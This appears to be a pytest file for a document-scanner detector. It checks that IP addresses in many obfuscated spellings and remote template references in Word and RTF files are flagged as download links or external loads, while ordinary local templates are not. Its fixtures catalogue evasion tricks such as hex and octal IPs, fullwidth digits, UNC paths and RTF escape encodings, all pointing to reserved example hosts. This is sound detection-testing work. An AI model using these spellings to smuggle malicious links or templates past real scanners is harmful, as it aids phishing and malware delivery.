"""CR-125. An address counts by the machine it leads to, not by its spelling. All hosts are reserved for examples."""

import pytest

from detectors.launch_targets import download_link, reaches_out
from detectors.office_commands import in_rtf
from detectors.qr_scanner import assess_url
from detectors.web_address import address, by_number, far_away, own_network
from tests.helpers import rel, rels_xml
from tests.test_document_links import _linked
from tests.test_document_objects import _office, _points, _scan, scanner  # noqa: F401

# What Chrome 159 makes of each spelling ("" = it refuses the address).
CHROME = [
    ("http://3221225985/a.exe", "192.0.2.1"),
    ("http://0xC0000201/a.exe", "192.0.2.1"),
    ("http://0300.0.2.1/a.exe", "192.0.2.1"),
    ("http://192.0.513/a.exe", "192.0.2.1"),
    ("http://192.0.2.1./a.exe", "192.0.2.1"),
    ("http:\\\\192.0.2.1\\a.exe", "192.0.2.1"),
    ("http:/192.0.2.1/a.exe", "192.0.2.1"),
    ("http:192.0.2.1/a.exe", "192.0.2.1"),
    ("http:////192.0.2.1/a.exe", "192.0.2.1"),
    ("ht\ntp://192.0.2.1/a.\texe", "192.0.2.1"),
    ("http://\uff11\uff19\uff12.0.2.1/a.exe", "192.0.2.1"),
    ("http://192\u30020.2.1/a.exe", "192.0.2.1"),
    ("http://1.2.3.4.5/a.exe", ""),
    ("http://256.1.1.1/a.exe", ""),
    ("http://4294967296/a.exe", ""),
    ("http://192.0.2.1:/a.exe", "192.0.2.1"),
    ("http://a@b@192.0.2.1/a.exe", "192.0.2.1"),
    ("\u0001 http://192.0.2.1/a.exe", "192.0.2.1"),
    ("http://192.0.2.1/a%2Eexe", "192.0.2.1"),
    ("http://192.0.2.1/x/../a.exe/.", "192.0.2.1"),
    ("http://192.0.2.1/a.exe#x", "192.0.2.1"),
    ("http://[::ffff:192.0.2.1]/a.exe", "[::ffff:c000:201]"),
    ("http://0xc0.0.2.0x1/a.exe", "192.0.2.1"),
    ("http://00000300.0.2.01/a.exe", "192.0.2.1"),
    ("http://192.0.2.1\\a.exe?x", "192.0.2.1"),
    ("http://%31%39%32.0.2.1/a.exe", "192.0.2.1"),
    ("http://08.0.0.1/a.exe", ""),
    ("http://1.2.3.0x/a.exe", "1.2.3.0"),
    ("http://1..2/a.exe", ""),
    ("http://192.0.2.1../a.exe", "192.0.2.1.."),
]
NUMBERS = ["192.0.2.1", "3221225985", "0xC0000201", "0300.0.2.1", "192.0.513", "0xc0.0.2.0x1", "192.0.2.1."]
B = chr(92)


@pytest.mark.parametrize("spelling,host", CHROME)
def test_an_address_is_read_as_a_browser_reads_it(spelling, host):
    where = address(spelling)
    assert where is not None and by_number(where.host) == (host in ("192.0.2.1", "1.2.3.0", "[::ffff:c000:201]"))
    assert download_link(spelling) == (by_number(where.host) and not spelling.endswith("/."))


@pytest.mark.parametrize("text,host", [
    (B * 2 + "h.example" + B + "s", "h.example"), ("//h.example/s", "h.example"), ("file://h.example/s", "h.example"),
    ("file:///" + B * 2 + "h.example" + B + "s", "h.example"), ("file:////h.example/s", "h.example"),
    ("file:" + B * 2 + "h.example" + B + "s", "h.example"), (B + "/h.example/s", "h.example"),
    (B * 2 + "?" + B + "UNC" + B + "h.example" + B + "s", "h.example"), ("url:http://h.example/a", "h.example"),
    (B * 2 + "h.example@SSL" + B + "s", "h.example@SSL"), ("file:///192.0.2.1/s", "192.0.2.1"),
    ("file:///C:/a", None), ("file:///C|/a", None), ("C:" + B + "a", None), ("file:///etc/hosts", None),
    ("file://localhost/Users/a", None), (B * 2 + "?" + B + "C:" + B + "a", None), (B * 2 + "." + B + "pipe" + B + "a", None),
    ("t.dotm", None), ("/a/b", None), ("", None), ("mailto:a@b.example", None), (B * 2, None),
])
def test_a_share_and_a_path_on_the_same_disk(text, host):
    where = address(text)
    assert (where and where.host) == host


def test_names_of_the_own_network_and_far_numbers():
    assert all(map(own_network, ["FS01", "files.corp.local", "nas.lan"]))
    assert not any(map(own_network, ["files.example.net", "3221225985", "h@SSL", "10.0.0.5", ""]))
    odd = ["files%2Eexample%2Enet", "files" + chr(0x3002) + "example" + chr(0xFF0E) + "net", "files.example.net%00.local"]
    assert not any(map(own_network, odd))
    assert all(map(far_away, ["192.0.2.1", "3221225985", "h@SSL", "2001-db8--1.ipv6-literal.net"]))
    assert not any(map(far_away, ["10.0.0.5", "192.168.1.9", "0x7f.1", "fe80--1.ipv6-literal.net", "FS01", "files.example.net"]))
    assert not any(map(by_number, ["2019", "9999999999", "256.1.1.1", "1.2.3.4.5", "08.0.0.1", "9" * 5000, "a1", "1..2"]))


@pytest.mark.parametrize("host", NUMBERS)
def test_a_number_in_each_spelling_counts_everywhere(scanner, tmp_path, host):
    link = f"http://{host}/setup.exe"
    for kind in ("pdf", "docx"):
        assert _points(_scan(scanner, tmp_path, "memo." + kind, _linked(tmp_path, kind, link))) == {"document_download_link": 35}
    assert list(in_rtf((r"{\field{\*\fldinst HYPERLINK " + f'"{link}"}}').encode())) == [("download-link", "")]
    assert any("IP address" in reason for reason in assess_url(link)[1])
    assert reaches_out(B * 2 + host + B + "s" + B + "a.docx", by_itself=False)


@pytest.mark.parametrize("query", ["?" + "x" * 9000, "#" + "x" * 9000])
def test_filler_behind_the_name_does_not_hide_a_download(scanner, tmp_path, query):
    raw = _linked(tmp_path, "pdf", "http://192.0.2.1/setup.exe" + query)
    assert _points(_scan(scanner, tmp_path, "memo.pdf", raw)) == {"document_download_link": 35}


def _related(tmp_path, kind, target):
    part = "document" if kind in ("hyperlink", "image") else "settings"
    return _office(tmp_path, {f"word/_rels/{part}.xml.rels": rels_xml(rel("rId2", kind, target))})


FAR = [
    "http://files.example.net/t.dotm", "http:" + B * 2 + "files.example.net" + B + "t.dotm", "http:/files.example.net/t.dotm",
    "url:http://files.example.net/t.dotm", "ht&#10;tp://files.example.net/t.dotm", "file:" + B * 2 + "files.example.net" + B + "s" + B + "t.dotm",
    B + "/files.example.net/s/t.dotm", "file:///" + B * 2 + "files.example.net" + B + "s" + B + "t.dotm", "http://10.0.0.5/t.dotm",
]


@pytest.mark.parametrize("kind", ["attachedTemplate", "oleObject", "frame", "subDocument"])
@pytest.mark.parametrize("target", FAR)
def test_a_part_that_loads_from_far_away(scanner, tmp_path, kind, target):
    """A frame and a part of a master document count 40, as before; a path that Office does not write so counts 70."""
    points = _points(_scan(scanner, tmp_path, "memo.docx", _related(tmp_path, kind, target)))
    low = kind in ("frame", "subDocument") and not target.startswith(("file:" + B * 2, B))
    assert points == {"external_relationship": 40 if low else 70}


@pytest.mark.parametrize("target", [
    "file:///C:" + B + "Users" + B + "demo" + B + "AppData" + B + "Roaming" + B + "Microsoft" + B + "Templates" + B + "Report.dotx",
    "file:///" + B * 2 + "FS01" + B + "Templates" + B + "Letter.dotx", "file:///" + B * 2 + "files.corp.local" + B + "Letter.dotx",
    "file:////Users/demo/Templates/Letter.dotx", "file://localhost/Users/demo/Letter.dotx", "http://intranet/Letter.dotx",
])
def test_the_template_of_an_ordinary_letter_is_no_alarm(scanner, tmp_path, target):
    """Word writes the place of every template but its own into the document. Before, that alone gave 70 points."""
    r = _scan(scanner, tmp_path, "letter.docx", _related(tmp_path, "attachedTemplate", target))
    assert r["risk_score"] == 0 and r["scan_status"] == "complete"


@pytest.mark.parametrize("kind", ["hyperlink", "image"])
@pytest.mark.parametrize("host,points", [
    ("192.0.2.1", 70), ("3221225985", 70), ("files.example.net@SSL", 70),
    ("192.168.1.9", 0), ("FS01", 0), ("files.example.net", 0),
])
def test_a_share_written_as_office_writes_it(scanner, tmp_path, kind, host, points):
    target = "file:///" + B * 2 + host + B + "share" + B + "a.docx"
    assert _scan(scanner, tmp_path, "memo.docx", _related(tmp_path, kind, target))["risk_score"] == points


def _u(text, form="u%d?"):
    return "".join(B + form % ord(c) for c in text)


URL = "http://files.example.net/t.dotm"
TEMPLATES = {
    "plain": " " + URL, "hex": " " + _u(URL, "'%02x"), "unicode": " " + _u(URL), "signed": " " + "".join(f"{B}u{ord(c) - 65536}?" for c in URL),
    "no fallback": B + "uc0 " + _u(URL, "u%d "), "break": "\r\n" + URL.replace("exam", "exam\r\n"), "group": "{" + URL + "}",
    "groups": " ht{" + B + "*" + B + "xyz abc}tp://files.example.net/t.dotm", "format": " ht" + B + "b0 tp://files.example.net/t.dotm",
    "bytes": " ht" + B + "bin3 }}}tp://files.example.net/t.dotm", "long": " " + URL + "?" + "x" * 9000, "number": "0 " + URL,
    "one inside": " x{" + B + "*" + B + "template " + URL + "}", "one inside its text": " ht{" + B + "*" + B + "template x}tp://files.example.net/t.dotm",
}


@pytest.mark.parametrize("star", ["*", "* ", "*\r\n", None])
@pytest.mark.parametrize("form", TEMPLATES)
def test_the_remote_template_of_an_rtf_file(scanner, tmp_path, form, star):
    """DoNot Team wrote the letters as signed Unicode escapes in 2021 (Proofpoint, "Injection is the New Black")."""
    group = "{" + (B + star if star else "") + B + "template" + TEMPLATES[form] + "}"
    r = _scan(scanner, tmp_path, "memo.rtf", ("{" + B + "rtf1 " + group + "Text" + B + "par}").encode())
    assert _points(r) == {"external_relationship": 70}


@pytest.mark.parametrize("text", [
    "{" + B + "*" + B + "template C:" + B * 2 + "Users" + B * 2 + "J" + B + "'fcrgen" + B * 2 + "Report.dotx}",
    "{" + B + "*" + B + "template " + B * 4 + "FS01" + B * 2 + "Letter.dotx}",
    "The folder D:" + B * 2 + "template http://files.example.net/ is new.", "{" + B + "*" + B + "templates http://files.example.net/}",
])
def test_an_ordinary_rtf_file_stays_quiet(scanner, tmp_path, text):
    assert _scan(scanner, tmp_path, "memo.rtf", ("{" + B + "rtf1 " + text + "}").encode())["risk_score"] == 0


@pytest.mark.parametrize("name,text", [
    ("query.iqy", "WEB\n1\nhttps://{}/table\n"), ("app.appinstaller", '<AppInstaller><MainPackage Uri="https://{}/a.msix"/></AppInstaller>'),
])
def test_settings_files_know_the_spellings(scanner, tmp_path, name, text):
    plain, *others = [_points(_scan(scanner, tmp_path, name, text.format(host).encode())) for host in NUMBERS]
    assert plain and all(points == plain for points in others)
